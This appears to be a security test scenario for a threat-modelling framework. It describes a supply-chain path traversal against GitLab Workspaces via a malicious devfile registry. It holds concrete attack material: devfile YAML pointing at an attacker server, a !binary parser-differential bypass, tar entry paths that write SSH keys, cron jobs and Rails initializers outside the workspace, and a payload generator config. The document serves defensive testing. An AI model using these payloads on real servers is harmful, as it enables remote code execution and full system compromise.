---
id: S-GL-PATH-TRAVERSAL-002
title: Path Traversal via Malicious Devfile Registry Archive
status: DRAFT
hypothesis: >
  A malicious devfile registry can serve a tar archive containing path
  traversal entries that escape the workspace boundary during extraction
  in the workspace provisioning flow, achieving arbitrary file write on
  the GitLab server.
targeted_invariants:
- INV-GL-DEVFILE-REGISTRY-SOURCE-AUTHORIZED
- INV-GL-ARCHIVE-ENTRY-BOUNDARY-ENFORCED
- INV-GL-ARCHIVE-EXTRACTION-BOUNDARY-ENFORCED
- INV-GL-WORKSPACE-BOUNDARY
- INV-GL-DEVFILE-PARSER-CONSISTENCY-ENFORCED
attack_vector:
  anchor:
    type: entry_point
    ref: EP-GL-WORKSPACE-API-CREATE
    description: POST /api/v4/workspaces
  manipulation:
    type: supply_chain
    details: >
      1. Attacker pushes .devfile.yaml with registryUrl pointing to
         attacker-controlled server.
      2. Attacker's registry serves tar archive with traversal entries
         (e.g., ../../../../var/opt/gitlab/.ssh/authorized_keys).
      3. Attacker creates workspace referencing that project.
      4. GitLab fetches and extracts the malicious archive during provisioning.
expected_outcome:
  if_vulnerable: >
    Tar archive entries are extracted to arbitrary locations on the host
    filesystem. Attacker's SSH key is written to /var/opt/gitlab/.ssh/authorized_keys.
    Attacker gains shell access as the git user. CVSS 9.9.
  if_secure: >
    Registry URL rejected (not on allowlist) at step 3. OR archive entries
    rejected at step 4 due to traversal sequences / boundary violation.
    No files created outside workspace root. Audit log records attempt.
---

## Targets

- **Concepts**: C-GL-DEVFILE, C-GL-DEVFILE-REGISTRY, C-GL-ARCHIVE, C-GL-WORKSPACE, C-GL-FILE
- **Entry Points**: EP-GL-WORKSPACE-API-CREATE
- **Interactions**: I-GL-DEVFILE-RESOLVE-001, I-GL-REGISTRY-FETCH-001, I-GL-ARCHIVE-EXTRACT-001
- **Flow**: F-GL-WORKSPACE-PROVISION

## Distinction from S-GL-PATH-TRAVERSAL-001

S-GL-PATH-TRAVERSAL-001 tests **direct API parameter manipulation** — the
attacker provides a malicious `file_path` to `EP-GL-WORKSPACE-API-WRITE`.

This scenario (S-GL-PATH-TRAVERSAL-002) tests the **supply chain attack vector** —
the attacker poisons a `.devfile.yaml` configuration that causes the system to
fetch and extract a malicious archive on the attacker's behalf. The attacker
never directly provides a file_path; instead, the path traversal is embedded
in tar archive entries served by an attacker-controlled registry.

## Prerequisites

- GitLab EE instance with Workspaces feature enabled
- Attacker has Developer-level access to any project (can push .devfile.yaml)
- GitLab server can make outbound HTTP requests (no strict egress filtering)

## Attack Setup

### Malicious Registry

```
attacker-server:8080/
├── v2index/index.json          # Stack index
└── devfiles/nodejs/archive.tar # Malicious archive (created with evilarc.py)
```

### Malicious Devfile

```yaml
schemaVersion: 2.2.0
parent:
  id: nodejs
  registryUrl: http://attacker-server:8080
```

The Doyensec exploit additionally uses a `!binary` YAML tag to create a
parser differential that bypasses schema validation:

```yaml
schemaVersion: 2.2.0
!binary parent:
  id: nodejs
  registryUrl: http://attacker-server:8080
```

### Malicious Archive

Created with `evilarc.py` to embed path traversal in tar entry names:

```
archive.tar entries:
  ../../../../var/opt/gitlab/.ssh/authorized_keys  →  attacker's SSH public key
```

## Payloads

**Supply chain payloads (via tar entry paths):**
- `../../../../var/opt/gitlab/.ssh/authorized_keys` (SSH key injection → RCE)
- `../../../../etc/cron.d/backdoor` (cron job → RCE)
- `../../../../var/opt/gitlab/gitlab-rails/etc/initializers/backdoor.rb` (Rails initializer → RCE)
- `../../../../tmp/cfse-test.txt` (benign proof of concept)

**YAML parser differential payloads (devfile):**
- `!binary parent:` (binary tag causes parser differential)
- `!!python/object:` (language-specific tag execution)
- `!include /etc/passwd` (external file inclusion)

## Negative Sequence

1. Attacker authenticates with Developer-level credentials (normal flow)
2. Attacker pushes `.devfile.yaml` to project repository with malicious `registry_url`
3. Attacker requests workspace creation: `POST /api/v4/workspaces`
4. System reads `.devfile.yaml` from repository
5. **SKIP**: YAML tag validation — `!binary` tag not rejected (INV-GL-DEVFILE-PARSER-CONSISTENCY-ENFORCED)
6. **SKIP**: Registry URL allowlist check (INV-GL-DEVFILE-REGISTRY-SOURCE-AUTHORIZED)
7. System contacts attacker's registry, downloads malicious tar archive
8. System begins extracting archive into workspace
9. **SKIP**: Entry path traversal check (INV-GL-ARCHIVE-ENTRY-BOUNDARY-ENFORCED)
10. **SKIP**: Path canonicalization (INV-GL-PATH-CANONICAL)
11. **SKIP**: Boundary enforcement (INV-GL-ARCHIVE-EXTRACTION-BOUNDARY-ENFORCED)
12. File written to `/var/opt/gitlab/.ssh/authorized_keys` with attacker's SSH key
13. Attacker SSHes to GitLab server as `git` user — full system compromise

## State Entailments in Scope

- **C-GL-DEVFILE.registry_url** ∧ **C-GL-DEVFILE-REGISTRY.trust_level**: Registry URL must be allowlisted before any fetch
- **C-GL-ARCHIVE.entry_paths** ∧ **C-GL-WORKSPACE.rootPath**: Every extracted path must resolve within workspace root
- **C-GL-FILE.state = created** → **C-GL-FILE.path ∈ C-GL-WORKSPACE.rootPath**: Any created file must exist within workspace boundary

## Acceptance Criteria

### Violation (vulnerability confirmed)

1. File successfully created outside workspace root directory
2. Attacker-specified content appears at traversed location
3. SSH key written to `/var/opt/gitlab/.ssh/authorized_keys`
4. Attacker can SSH to GitLab server as `git` user

### Enforcement (protection working)

1. Registry URL rejected with "untrusted registry" error (step 6 blocks)
2. OR: Archive entry rejected with "path traversal detected" error (step 9 blocks)
3. OR: Extraction rejected with "outside workspace boundary" error (step 11 blocks)
4. No files created outside workspace root (verified via system inspection)
5. Audit logs record the attempted attack with full context

## Generator

```yaml
id: GEN-SUPPLY-CHAIN-TRAVERSAL
name: Supply Chain Path Traversal Generator
strategy: supply_chain_poison
config:
  poison_vector: devfile_registry_url
  archive_payloads:
    - type: traversal
      patterns: ["../../../../", "../../../"]
      targets:
        - "/var/opt/gitlab/.ssh/authorized_keys"
        - "/etc/cron.d/backdoor"
        - "/tmp/cfse-test.txt"
    - type: symlink
      targets:
        - link_name: "normal_file"
          link_target: "/etc/passwd"
    - type: absolute
      paths: ["/etc/passwd", "/tmp/pwned.txt"]
  yaml_payloads:
    - type: parser_differential
      tags: ["!binary", "!!python/object", "!include"]
```

## Notes

This scenario represents a more sophisticated attack than S-GL-PATH-TRAVERSAL-001
because:
1. The attacker never directly provides a malicious file_path to an API
2. The path traversal is embedded in an archive served by an external server
3. The attack exploits a multi-step provisioning flow with multiple trust boundaries
4. A YAML parser differential may be needed to bypass devfile validation
5. The attack requires controlling only a `.devfile.yaml` in any repository
